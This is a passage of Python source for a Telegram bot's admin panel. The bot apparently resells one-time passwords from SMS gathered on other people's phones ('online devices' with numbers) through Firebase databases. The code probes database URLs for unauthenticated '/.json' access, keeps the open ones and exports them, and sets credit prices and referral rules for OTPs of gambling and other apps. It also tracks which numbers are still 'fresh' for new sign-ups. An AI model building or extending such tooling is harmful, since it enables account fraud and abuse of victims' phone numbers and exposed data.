                f"<b>┗━━━━━━━━━━━━━━━━━━━━━━━━┛</b>\n\n"
                f'<tg-emoji emoji-id="5039539210072097557">👑</tg-emoji> <b>Admin:</b> <a href="{OWNER_CONTACT_URL}">@{OWNER_USERNAME}</a>\n\n'
                f'<tg-emoji emoji-id="5967321939226661090">📝</tg-emoji> <i>Send your redeem key below in the chat:</i>\n'
                f"<code>NEOLEAKSXXXXXX</code>\n\n"
                f"Or command: <code>/redeem NEOLEAKS-XXXXXXXXXXXX</code>\n\n"
                f'<tg-emoji emoji-id="5967619945532494648">❌</tg-emoji> Cancel: <code>/cancel</code>',
                reply_markup=InlineKeyboardMarkup([
                    [InlineKeyboardButton("Contact Admin", url=OWNER_CONTACT_URL, style="primary")],
                    [InlineKeyboardButton("Back to Menu", callback_data="home", icon_custom_emoji_id="5967619945532494648", style="primary")]
                ])
            )
            return

        if data.startswith("qgen:") and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            parts = data.split(":")
            if len(parts) == 3:
                rupees = int(parts[1])
                mu = int(parts[2])
                k = create_key_record(chat_id, rupees, mu)
                await save_data_async()
                pending_action.pop(chat_id, None)
                msg = (
                    "✅ <b>KEY GENERATED SUCCESSFULLY</b>\n"
                    "━━━━━━━━━━━━━━━━━━\n"
                    f"🔑 <b>Key:</b> <code>{k}</code>\n"
                    f"💰 <b>Rupees Value:</b> ₹{rupees}\n"
                    f"👥 <b>Max Users:</b> {mu}\n\n"
                    f"Send to user:\n<code>/redeem {k}</code>"
                )
                await safe_edit(query, msg, reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Admin Panel", callback_data="admin_refresh")]]))
                return

        if data == "admin_keygen" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            pending_action[chat_id] = {"action": "admin_keygen"}
            kb = InlineKeyboardMarkup([
                [InlineKeyboardButton("₹30 (1 User)", callback_data="qgen:30:1"), InlineKeyboardButton("₹50 (1 User)", callback_data="qgen:50:1")],
                [InlineKeyboardButton("₹100 (1 User)", callback_data="qgen:100:1"), InlineKeyboardButton("₹50 (100 Users)", callback_data="qgen:50:100")],
                [InlineKeyboardButton("Back to Users", callback_data="admin_users_menu"), InlineKeyboardButton("Admin Panel", callback_data="admin_refresh")]
            ])
            await safe_edit(query,
                "🔑 <b>GENERATE REDEEM KEY</b>\n━━━━━━━━━━━━━━━━━━\n"
                "Click a quick button above OR send:\n"
                "<code>RUPEES [USERS]</code>\n\n"
                "Examples:\n"
                "• <code>50</code>  → ₹50 (1 User)\n"
                "• <code>50 100</code> → ₹50 (100 Users)\n"
                "• <code>100 5</code>  → ₹100 (5 Users)\n\n"
                "Or command: <code>/gen 50 100</code>\n\n"
                "❌ Cancel: /cancel",
                reply_markup=kb)
            return

        if data == "admin_dblist" and (is_admin or chat_id in ADMIN_IDS):
            if not DATABASES:
                await safe_edit(query, "🗄 <b>DATABASE LIST</b>\n━━━━━━━━━━━━━━━━━━\nNo databases added yet.\n\n➕ Upload a .txt file or click 'Add Firebase' to add.", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Back to Users", callback_data="admin_users_menu"), InlineKeyboardButton("Admin Panel", callback_data="admin_refresh")]]))
                return
            lines = [f"🗄 <b>DATABASE LIST ({len(DATABASES)})</b>\n━━━━━━━━━━━━━━━━━━"]
            for i, (name, url) in enumerate(list(DATABASES.items())[:25], 1):
                lines.append(f"{i}. <b>{name}</b>:\n   <code>{url}</code>")
            if len(DATABASES) > 25:
                lines.append(f"\n<i>...and {len(DATABASES) - 25} more databases.</i>")
            text = "\n".join(lines)
            if len(text) > 4000:
                text = text[:3900] + "\n\n...[truncated]"
            await safe_edit(query, text, reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Back to Users", callback_data="admin_users_menu"), InlineKeyboardButton("Admin Panel", callback_data="admin_refresh")]]))
            return

        if data == "admin_cleandead" and (is_admin or chat_id in ADMIN_IDS):
            if not DATABASES:
                await query.answer("No databases added yet.", show_alert=True)
                return
            await query.answer("Cleaning dead databases...", show_alert=False)
            wait_m = await query.message.reply_text("🧹 <b>Testing all loaded databases...</b>\nRemoving dead/locked databases...", parse_mode="HTML")
            session = await get_http_session()
            working_dbs = {}
            removed = 0
            for tag, u in list(DATABASES.items()):
                try:
                    async with session.get(f"{u}/.json?shallow=true", timeout=aiohttp.ClientTimeout(total=4)) as r:
                        if r.status == 200:
                            working_dbs[tag] = u
                        else:
                            removed += 1
                except Exception:
                    removed += 1
            DATABASES.clear()
            DATABASES.update(working_dbs)
            CUSTOM_DATABASES.clear()
            CUSTOM_DATABASES.update(working_dbs)
            if os.path.exists(FIREBASE_TXT):
                try:
                    with open(FIREBASE_TXT, "w", encoding="utf-8") as f:
                        for k, v in working_dbs.items():
                            f.write(f"{k}: {v}\n")
                except Exception:
                    pass
            await save_data_async()
            try: await wait_m.delete()
            except: pass
            await safe_edit(query,
                f"🧹 <b>CLEANUP COMPLETED</b>\n━━━━━━━━━━━━━━━━━━\n"
                f"✅ <b>Working DBs Kept:</b> {len(working_dbs)}\n"
                f"🗑 <b>Dead/Locked Removed:</b> {removed}\n"
                f"🗄 <b>Total Active DBs:</b> {len(DATABASES)}",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Back to Firebase", callback_data="admin_firebase_menu"), InlineKeyboardButton("Admin Panel", callback_data="admin_refresh")]])
            )
            return

        if data == "admin_cleardbs" and (is_admin or chat_id in ADMIN_IDS):
            DATABASES.clear()
            CUSTOM_DATABASES.clear()
            GLOBAL_DEVICE_CACHE.clear()
            if os.path.exists(FIREBASE_TXT):
                try: open(FIREBASE_TXT, "w").close()
                except: pass
            await save_data_async()
            await query.answer("✅ All databases cleared!", show_alert=True)
            await safe_edit(query, "✅ <b>All databases have been cleared!</b>\nYou can now upload a fresh .txt file to add databases.", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Back to Users", callback_data="admin_users_menu"), InlineKeyboardButton("Admin Panel", callback_data="admin_refresh")]]))
            return

        if data == "admin_givecredit" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            pending_action[chat_id] = {"action": "give_rupees"}
            await safe_edit(query,
                "💰 <b>GIVE RUPEES TO USER</b>\n━━━━━━━━━━━━━━━━━━\n"
                "Send in format:\n"
                "<code>USER_ID AMOUNT</code>\n\n"
                "Example:\n"
                "<code>6390225218 100</code>  (Adds ₹100)\n"
                "<code>6390225218 -50</code>  (Deducts ₹50)\n\n"
                "Or command:\n<code>/addrupees USER_ID AMOUNT</code>\n\n"
                "❌ Cancel: /cancel",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Back to Users", callback_data="admin_users_menu"), InlineKeyboardButton("Admin Panel", callback_data="admin_refresh")]]))
            return

        if data == "admin_clearcredit" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            pending_action[chat_id] = {"action": "clear_credit"}
            await safe_edit(query,
                "💸 <b>CLEAR USER CREDITS (RESET TO 0)</b>\n━━━━━━━━━━━━━━━━━━\n"
                "Send target <b>USER_ID</b> to wipe out / reset all credits to 0:\n\n"
                "Example:\n"
                "<code>6390225218</code>\n\n"
                "Or command:\n<code>/clearcredit USER_ID</code>\n\n"
                "❌ Cancel: /cancel",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Back to Users", callback_data="admin_users_menu"), InlineKeyboardButton("Admin Panel", callback_data="admin_refresh")]]))
            return

        if data == "admin_ban_user" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            pending_action[chat_id] = {"action": "ban_user"}
            await safe_edit(query,
                "🚫 <b>BAN USER FROM BOT</b>\n━━━━━━━━━━━━━━━━━━\n"
                "Send target <b>USER_ID</b> to ban from using this bot:\n\n"
                "Example:\n"
                "<code>6390225218</code>\n\n"
                "Or command:\n<code>/ban USER_ID</code>\n\n"
                "❌ Cancel: /cancel",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Back to Users", callback_data="admin_users_menu"), InlineKeyboardButton("Admin Panel", callback_data="admin_refresh")]]))
            return

        if data == "admin_unban_user" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            pending_action[chat_id] = {"action": "unban_user"}
            await safe_edit(query,
                "✅ <b>UNBAN USER</b>\n━━━━━━━━━━━━━━━━━━\n"
                "Send target <b>USER_ID</b> to unban:\n\n"
                "Example:\n"
                "<code>6390225218</code>\n\n"
                "Or command:\n<code>/unban USER_ID</code>\n\n"
                "❌ Cancel: /cancel",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Back to Users", callback_data="admin_users_menu"), InlineKeyboardButton("Admin Panel", callback_data="admin_refresh")]]))
            return

        if data == "admin_keys" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            await safe_edit(query, keys_list_text(), reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Back to Users", callback_data="admin_users_menu"), InlineKeyboardButton("Admin Panel", callback_data="admin_refresh")]]))
            return

        if data.startswith("fb_approve:") and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            target_uid = data.split(":")[1]
            fb_item = PENDING_FEEDBACKS.get(target_uid) or pending_feedback.get(int(target_uid) if target_uid.isdigit() else 0)
            posted = False
            posted_msg_id = None
            if FEEDBACK_GROUP_ID:
                try:
                    sent_fb = await ctx.bot.copy_message(
                        chat_id=FEEDBACK_GROUP_ID,
                        from_chat_id=query.message.chat_id,
                        message_id=query.message.message_id
                    )
                    posted = True
                    posted_msg_id = sent_fb.message_id if sent_fb else None
                except Exception as e:
                    tlog(f"copy_message to group error: {e}")
                    # If copy_message failed, fallback to send_photo / send_message
                    if fb_item:
                        try:
                            p_id = fb_item.get("photo_id") or fb_item.get("photo_file_id")
                            caption = fb_item.get("caption") or fb_item.get("review_caption")
                            if p_id:
                                sent_fb2 = await ctx.bot.send_photo(chat_id=FEEDBACK_GROUP_ID, photo=p_id, caption=caption, parse_mode="HTML")
                                posted_msg_id = sent_fb2.message_id if sent_fb2 else None
                            elif caption:
                                sent_fb2 = await ctx.bot.send_message(chat_id=FEEDBACK_GROUP_ID, text=caption, parse_mode="HTML")
                                posted_msg_id = sent_fb2.message_id if sent_fb2 else None
                            posted = True
                        except Exception as e2:
                            tlog(f"send_photo to group error: {e2}")

            if posted:
                await query.answer("✅ Feedback approved & sent to group!", show_alert=True)
                if fb_item:
                    fb_item["status"] = "approved"
                await save_data_async()
                try:
                    app_label = f"✅ <b>FEEDBACK APPROVED & POSTED TO GROUP!</b>\nTarget Group: <code>{FEEDBACK_GROUP_ID}</code>"
                    if getattr(query.message, "photo", None):
                        await query.message.edit_caption(caption=app_label, parse_mode="HTML")
                    else:
                        await query.message.edit_text(text=app_label, parse_mode="HTML")
                except Exception:
                    try: await query.message.edit_reply_markup(reply_markup=None)
                    except: pass
                if target_uid.isdigit():
                    try:
                        await ctx.bot.send_message(
                            chat_id=int(target_uid),
                            text="🎉 <b>Your feedback has been approved and published in our official community group!</b>\nThank you for your valuable support!",
                            parse_mode="HTML"
                        )
                    except Exception:
                        pass
            else:
                await query.answer(f"⚠️ Could not post to group ({FEEDBACK_GROUP_ID})! Ensure bot is admin in group.", show_alert=True)
            return

        if data.startswith("fb_reject:") and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            target_uid = data.split(":")[1]
            fb_item = PENDING_FEEDBACKS.get(target_uid) or pending_feedback.get(int(target_uid) if target_uid.isdigit() else 0)
            if fb_item:
                fb_item["status"] = "rejected"
            await save_data_async()
            await query.answer("❌ Feedback rejected.", show_alert=False)
            try:
                rej_label = "❌ <b>FEEDBACK REJECTED</b>"
                if getattr(query.message, "photo", None):
                    await query.message.edit_caption(caption=rej_label, parse_mode="HTML")
                else:
                    await query.message.edit_text(text=rej_label, parse_mode="HTML")
            except Exception:
                try: await query.message.edit_reply_markup(reply_markup=None)
                except: pass
            return

        if data == "admin_export_dbs" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            if not DATABASES:
                await query.answer("No databases loaded to export!", show_alert=True)
                return
            await query.answer("Exporting all databases...", show_alert=False)
            txt_lines = []
            for tag, u in DATABASES.items():
                txt_lines.append(f"{tag}: {u}")
            file_data = "\n".join(txt_lines).encode("utf-8")
            bio = io.BytesIO(file_data)
            bio.name = "all_firebase_dbs.txt"
            await ctx.bot.send_document(
                chat_id=chat_id,
                document=bio,
                filename="all_firebase_dbs.txt",
                caption=f"📁 <b>Exported All Firebase DBs</b>\nTotal: <code>{len(DATABASES)}</code> databases",
                parse_mode="HTML"
            )
            return

        if data == "admin_toggle_maintenance" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            MAINTENANCE_MODE = not MAINTENANCE_MODE
            await save_data_async()
            await query.answer(f"Maintenance Mode: {'ON 🔴' if MAINTENANCE_MODE else 'OFF 🟢'}", show_alert=True)
            await safe_edit(query, admin_panel_text(bot_token), reply_markup=admin_keyboard(bot_token))
            return

        if data in ("admin_deldevice", "admin_input_del_id") and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            pending_action[chat_id] = {"action": "delete_device"}
            text_del = (
                "🗑 <b>DELETE DEVICE FROM BOT &amp; FIREBASE</b>\n"
                "━━━━━━━━━━━━━━━━━━\n"
                f"Total Deleted Devices: <code>{len(DELETED_DEVICES)}</code>\n\n"
                "👉 Send the <b>Device ID</b> in chat to delete it permanently from Firebase and the bot.\n"
                "👉 Or send: <code>/deldevice &lt;device_id&gt;</code>\n\n"
                "❌ <i>To cancel, click below or send /cancel</i>"
            )
            kb_del = InlineKeyboardMarkup([
                [InlineKeyboardButton("Pick from Online Devices", callback_data="admin_pick_del:0", style="primary")],
                [InlineKeyboardButton("Back to Admin", callback_data="admin_refresh", style="primary")]
            ])
            await safe_edit(query, text_del, reply_markup=kb_del)
            return

        if data.startswith("admin_pick_del:") and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            page = int(data.split(":")[1])
            online_devs = await get_devices_for_user(bot_token, chat_id)
            if not online_devs:
                await query.answer("No online devices found!", show_alert=True)
                return
            PAGE_SZ = 8
            total_pages = max(1, (len(online_devs) + PAGE_SZ - 1) // PAGE_SZ)
            page = max(0, min(page, total_pages - 1))
            page_devs = online_devs[page * PAGE_SZ : (page + 1) * PAGE_SZ]

            rows = []
            for d in page_devs:
                num = d.numbers[0] if d.numbers else d.id[:8]
                rows.append([InlineKeyboardButton(f"🗑 Delete {d.name} ({num})", callback_data=f"admin_do_del:{d.id}", style="danger")])

            nav = []
            if page > 0:
                nav.append(InlineKeyboardButton("Prev", callback_data=f"admin_pick_del:{page-1}"))
            nav.append(InlineKeyboardButton(f"{page+1}/{total_pages}", callback_data="noop"))
            if page < total_pages - 1:
                nav.append(InlineKeyboardButton("Next", callback_data=f"admin_pick_del:{page+1}"))
            if nav:
                rows.append(nav)
            rows.append([InlineKeyboardButton("Back", callback_data="admin_deldevice")])

            await safe_edit(query, f"🗑 <b>SELECT A DEVICE TO DELETE ({page+1}/{total_pages}):</b>\nClicking a device will permanently erase it from Firebase.", reply_markup=InlineKeyboardMarkup(rows))
            return

        if data.startswith("admin_do_del:") and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            target_dev_id = data.split(":", 1)[1]
            await query.answer("⏳ Deleting device from Firebase...")
            ok, msg = await delete_device_by_id(target_dev_id)
            await safe_edit(query, f"✅ <b>Device Deleted:</b>\n{msg}", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Back to Delete Menu", callback_data="admin_deldevice")]]))
            return

        if data.startswith("admin_del_one:") and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            target_dev_id = data.split(":", 1)[1]
            await query.answer("⏳ Deleting device from Firebase...")
            ok, msg = await delete_device_by_id(target_dev_id)
            await safe_edit(query, f"✅ <b>Device Deleted:</b>\n{msg}", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Back to Menu", callback_data="home")]]))
            return

        if data == "admin_app_ref_limits" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            pending_action.pop(chat_id, None)
            lines = [
                "<b>🎁 APP REFERRAL LIMITS & REQUIREMENTS</b>\n"
                "━━━━━━━━━━━━━━━━━━\n"
                "<i>Set how many referrals are required to get 1 OTP for each app.</i>\n"
                "• 0 Referrals = No referral requirement.\n"
                "• e.g. 2 Referrals = User needs 2 referrals to unlock 1 OTP of that app.\n\n"
                "<b>Current Rules:</b>"
            ]
            all_apps = list(APP_CONFIGS) + [{"key": ak, "name": ad["name"]} for ak, ad in CUSTOM_APPS.items()]
            for a in all_apps:
                k = a["key"]
                r = APP_REFERRAL_REQ.get(k, 0)
                status_str = f"<b>{r} Referrals per OTP</b>" if r > 0 else "0 Referrals (None / Free)"
                lines.append(f"• <b>{a['name']}:</b> {status_str}")
            lines.append("\n<tg-emoji emoji-id=\"5350722806281676158\">✅</tg-emoji> <i>Tap an app below to set its referral limit:</i>")
            await safe_edit(query, "\n".join(lines), reply_markup=build_admin_app_ref_limits_keyboard())
            return

        if data.startswith("admin_app_ref_app:") and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            app_k = data.split(":", 1)[1]
            app_name = APP_NAMES.get(app_k, app_k)
            curr_r = APP_REFERRAL_REQ.get(app_k, 0)
            text_prompt = (
                f"<b>⚙️ SET REFERRAL REQUIREMENT — {app_name.upper()}</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"App: <b>{app_name}</b> (<code>{app_k}</code>)\n"
                f"Current: <b>{curr_r} Referrals per 1 OTP</b>\n\n"
                f"<i>Select a quick preset or tap 'Enter Custom Number':</i>"
            )
            await safe_edit(query, text_prompt, reply_markup=build_admin_ref_presets_keyboard(app_k))
            return

        if data.startswith("admin_set_ref_val:") and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            parts = data.split(":")
            app_k = parts[1]
            val = int(parts[2])
            if val <= 0:
                APP_REFERRAL_REQ.pop(app_k, None)
            else:
                APP_REFERRAL_REQ[app_k] = val
            await save_data_async()
            app_name = APP_NAMES.get(app_k, app_k)
            await query.answer(f"✅ {app_name} requirement set to {val} Referrals/OTP", show_alert=True)
            lines = [
                "<b>🎁 APP REFERRAL LIMITS & REQUIREMENTS</b>\n"
                "━━━━━━━━━━━━━━━━━━\n"
                "<i>Set how many referrals are required to get 1 OTP for each app.</i>\n"
                "• 0 Referrals = No referral requirement.\n"
                "• e.g. 2 Referrals = User needs 2 referrals to unlock 1 OTP of that app.\n\n"
                "<b>Current Rules:</b>"
            ]
            all_apps = list(APP_CONFIGS) + [{"key": ak, "name": ad["name"]} for ak, ad in CUSTOM_APPS.items()]
            for a in all_apps:
                k = a["key"]
                r = APP_REFERRAL_REQ.get(k, 0)
                status_str = f"<b>{r} Referrals per OTP</b>" if r > 0 else "0 Referrals (None / Free)"
                lines.append(f"• <b>{a['name']}:</b> {status_str}")
            lines.append("\n<tg-emoji emoji-id=\"5350722806281676158\">✅</tg-emoji> <i>Tap an app below to set its referral limit:</i>")
            await safe_edit(query, "\n".join(lines), reply_markup=build_admin_app_ref_limits_keyboard())
            return

        if data.startswith("admin_set_ref_custom:") and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            app_k = data.split(":", 1)[1]
            app_name = APP_NAMES.get(app_k, app_k)
            pending_action[chat_id] = {"action": "set_app_ref_req", "app_key": app_k}
            text_in = (
                f"✏️ <b>ENTER REFERRAL REQUIREMENT — {app_name.upper()}</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"Send the number of referrals required for <b>1 OTP</b> of <b>{app_name}</b>.\n\n"
                f"• Example: <code>1</code>, <code>2</code>, <code>3</code>, <code>5</code>\n"
                f"• Send <code>0</code> to remove referral requirement.\n\n"
                f"❌ Type /cancel to cancel."
            )
            kb_canc = InlineKeyboardMarkup([[InlineKeyboardButton("Cancel", callback_data="admin_app_ref_limits", icon_custom_emoji_id="5967619945532494648")]])
            await safe_edit(query, text_in, reply_markup=kb_canc)
            return

        if data == "admin_daily_free_menu" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            pending_action.pop(chat_id, None)
            text_free_lim = (
                f"<b>🆓 DAILY FREE APPS OTP LIMIT</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"Current Limit: <b>{DAILY_FREE_APP_OTP_LIMIT} Free OTPs / day</b> per user.\n\n"
                f"<i>Free users can take up to this many free app OTPs per day across all free services.</i>\n\n"
                f"Select a quick preset or tap 'Enter Custom Limit':"
            )
            await safe_edit(query, text_free_lim, reply_markup=build_admin_daily_free_keyboard())
            return

        if data.startswith("admin_set_free_val:") and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            val = int(data.split(":", 1)[1])
            DAILY_FREE_APP_OTP_LIMIT = max(1, val)
            await save_data_async()
            await query.answer(f"✅ Daily free limit set to {DAILY_FREE_APP_OTP_LIMIT} OTPs/day", show_alert=True)
            text_free_lim = (
                f"<b>🆓 DAILY FREE APPS OTP LIMIT</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"Current Limit: <b>{DAILY_FREE_APP_OTP_LIMIT} Free OTPs / day</b> per user.\n\n"
                f"<i>Free users can take up to this many free app OTPs per day across all free services.</i>\n\n"
                f"Select a quick preset or tap 'Enter Custom Limit':"
            )
            await safe_edit(query, text_free_lim, reply_markup=build_admin_daily_free_keyboard())
            return

        if data == "admin_set_free_limit_custom" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            pending_action[chat_id] = {"action": "set_daily_free_limit"}
            text_in = (
                "✏️ <b>ENTER DAILY FREE APP OTP LIMIT</b>\n"
                "━━━━━━━━━━━━━━━━━━\n"
                "Send the number of free app OTPs allowed per user per day.\n\n"
                "• Example: <code>5</code>, <code>10</code>, <code>20</code>\n\n"
                "❌ Type /cancel to cancel."
            )
            kb_canc = InlineKeyboardMarkup([[InlineKeyboardButton("Cancel", callback_data="admin_daily_free_menu", icon_custom_emoji_id="5967619945532494648")]])
            await safe_edit(query, text_in, reply_markup=kb_canc)
            return

        if data == "admin_app_pricing" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            pricing_lines = [
                "<b>⚙️ APP PRICING & CREDIT CONTROLS</b>\n━━━━━━━━━━━━━━━━━━\nTap any app button below to toggle between <b>FREE (0 Cr)</b> and <b>PAID (10 Cr)</b>:\n"
            ]
            for a in APP_CONFIGS:
                c = APP_COSTS.get(a["key"], 0)
                pricing_lines.append(f"• <b>{a['name']}:</b> {'10 Credits (PAID)' if c > 0 else '0 Credits (FREE)'}")
            await safe_edit(query, "\n".join(pricing_lines), reply_markup=build_admin_app_pricing_keyboard())
            return

        if data.startswith("app_toggle_cost:") and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            app_to_toggle = data.split(":", 1)[1]
            curr_c = APP_COSTS.get(app_to_toggle, 0)
            new_c = 0 if curr_c > 0 else 10
            APP_COSTS[app_to_toggle] = new_c
            await save_data_async()
            await query.answer(f"✅ {APP_NAMES.get(app_to_toggle, app_to_toggle)} set to {'FREE' if new_c == 0 else '10 Credits'}", show_alert=False)
            pricing_lines = [
                "<b>⚙️ APP PRICING & CREDIT CONTROLS</b>\n━━━━━━━━━━━━━━━━━━\nTap any app button below to toggle between <b>FREE (0 Cr)</b> and <b>PAID (10 Cr)</b>:\n"
            ]
            for a in APP_CONFIGS:
                c = APP_COSTS.get(a["key"], 0)
                pricing_lines.append(f"• <b>{a['name']}:</b> {'10 Credits (PAID)' if c > 0 else '0 Credits (FREE)'}")
            await safe_edit(query, "\n".join(pricing_lines), reply_markup=build_admin_app_pricing_keyboard())
            return

        if data == "admin_add_app" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            pending_action[chat_id] = {"action": "admin_add_app"}
            text_prompt = (
                "➕ <b>ADD CUSTOM APP / SERVICE</b>\n"
                "━━━━━━━━━━━━━━━━━━\n"
                "Send the details to create a button and auto-detect OTPs:\n\n"
                "<b>Format:</b>\n"
                "<code>App Name | Emoji ID | Keywords / Pattern | Cost (Optional)</code>\n\n"
                "<b>Examples:</b>\n"
                "• <code>Yono Games | 5866355487255039002 | yono, yonogames | 0</code>\n"
                "• <code>Wingo | 5371073280453140645 | wingo, daman | 0</code>\n\n"
                "<b>Parameters:</b>\n"
                "• <b>App Name:</b> Text shown on the button\n"
                "• <b>Emoji ID:</b> Telegram Custom Emoji ID or standard emoji\n"
                "• <b>Keywords:</b> Words/phrases in the OTP SMS/sender (comma separated)\n"
                "• <b>Cost:</b> Credit cost (0 = FREE)\n\n"
                "❌ Cancel: /cancel"
            )
            kb = InlineKeyboardMarkup([[InlineKeyboardButton("Cancel", callback_data="admin_refresh", icon_custom_emoji_id="5967619945532494648")]])
            await safe_edit(query, text_prompt, reply_markup=kb)
            return

        if data == "admin_list_apps" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            pending_action.pop(chat_id, None)
            if not CUSTOM_APPS:
                text_empty = (
                    "📱 <b>CUSTOM APPS LIST</b>\n"
                    "━━━━━━━━━━━━━━━━━━\n"
                    "<i>No custom apps added yet.</i>\n\n"
                    "Tap <b>Add Custom App</b> to add games or apps like Yono Games, Wingo, etc."
                )
                kb_empty = InlineKeyboardMarkup([
                    [InlineKeyboardButton("➕ Add Custom App", callback_data="admin_add_app", icon_custom_emoji_id="5474348994605891991")],
                    [InlineKeyboardButton("Back to Admin", callback_data="admin_refresh", icon_custom_emoji_id="5967619945532494648")]
                ])
                await safe_edit(query, text_empty, reply_markup=kb_empty)
                return

            lines = [
                f"📱 <b>CUSTOM APPS LIST ({len(CUSTOM_APPS)})</b>\n━━━━━━━━━━━━━━━━━━\n"
            ]
            kb_rows = []
            for ak, ad in CUSTOM_APPS.items():
                c = APP_COSTS.get(ak, 0)
                cost_str = f"{c} Credits" if c > 0 else "FREE"
                eid = ad.get("emoji", "5474348994605891991")
                lines.append(
                    f'<tg-emoji emoji-id="{eid}">🎮</tg-emoji> <b>{ad["name"]}</b> (<code>{ak}</code>)\n'
                    f"   🎯 Pattern: <code>{ad.get('pattern', ak)}</code> | 💎 {cost_str}\n"
                )
                kb_rows.append([
                    InlineKeyboardButton(f"🗑 Delete {ad['name']}", callback_data=f"admin_del_app:{ak}", icon_custom_emoji_id="5967619945532494648")
                ])
            kb_rows.append([
                InlineKeyboardButton("➕ Add Another App", callback_data="admin_add_app", icon_custom_emoji_id="5474348994605891991"),
                InlineKeyboardButton("Back to Admin", callback_data="admin_refresh", icon_custom_emoji_id="5967619945532494648")
            ])
            await safe_edit(query, "\n".join(lines), reply_markup=InlineKeyboardMarkup(kb_rows))
            return

        if data.startswith("admin_del_app:") and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            app_del_key = data.split(":", 1)[1]
            deleted = delete_custom_app(app_del_key)
            if deleted:
                await save_data_async()
                await query.answer(f"✅ App {app_del_key} deleted!", show_alert=True)
            else:
                await query.answer("❌ App not found!", show_alert=True)
            if not CUSTOM_APPS:
                await safe_edit(query, "📱 <b>CUSTOM APPS LIST</b>\n━━━━━━━━━━━━━━━━━━\n<i>All custom apps removed.</i>", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Back to Admin", callback_data="admin_refresh")]]))
            else:
                lines = [f"📱 <b>CUSTOM APPS LIST ({len(CUSTOM_APPS)})</b>\n━━━━━━━━━━━━━━━━━━\n"]
                kb_rows = []
                for ak, ad in CUSTOM_APPS.items():
                    c = APP_COSTS.get(ak, 0)
                    cost_str = f"{c} Credits" if c > 0 else "FREE"
                    eid = ad.get("emoji", "5474348994605891991")
                    lines.append(f'<tg-emoji emoji-id="{eid}">🎮</tg-emoji> <b>{ad["name"]}</b> (<code>{ak}</code>)\n   🎯 Pattern: <code>{ad.get("pattern", ak)}</code> | 💎 {cost_str}\n')
                    kb_rows.append([InlineKeyboardButton(f"🗑 Delete {ad['name']}", callback_data=f"admin_del_app:{ak}")])
                kb_rows.append([InlineKeyboardButton("➕ Add Another App", callback_data="admin_add_app"), InlineKeyboardButton("Back to Admin", callback_data="admin_refresh")])
                await safe_edit(query, "\n".join(lines), reply_markup=InlineKeyboardMarkup(kb_rows))
            return

        if (data.startswith("admin_app_status:") or data == "admin_app_status") and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            sub = data.split(":", 1)[1] if ":" in data else "overview"
            
            if sub == "overview" or sub == "scan":
                if sub == "scan":
                    await query.answer("🔄 Scanning active devices & numbers...", show_alert=False)
                total_valid_numbers, online_dev_count, summary = get_app_login_status_summary()
                
                hdr = (
                    "<b>┏━━━━━━━━━━━━━━━━━━━━━━━━┓</b>\n"
                    "<b>┃   📱 NUMBERS APP LOGIN STATUS  ┃</b>\n"
                    "<b>┗━━━━━━━━━━━━━━━━━━━━━━━━┛</b>\n\n"
                    f"📞 <b>Total Active Numbers :</b> <code>{total_valid_numbers}</code>\n"
                    f"🟢 <b>Online Working Phones:</b> <code>{online_dev_count}</code>\n"
                    "<i>Live tracking of which numbers are Fresh (Never Logged In) vs Logged In / Used for each app:</i>\n"
                    "━━━━━━━━━━━━━━━━━━━━━━━━━\n"
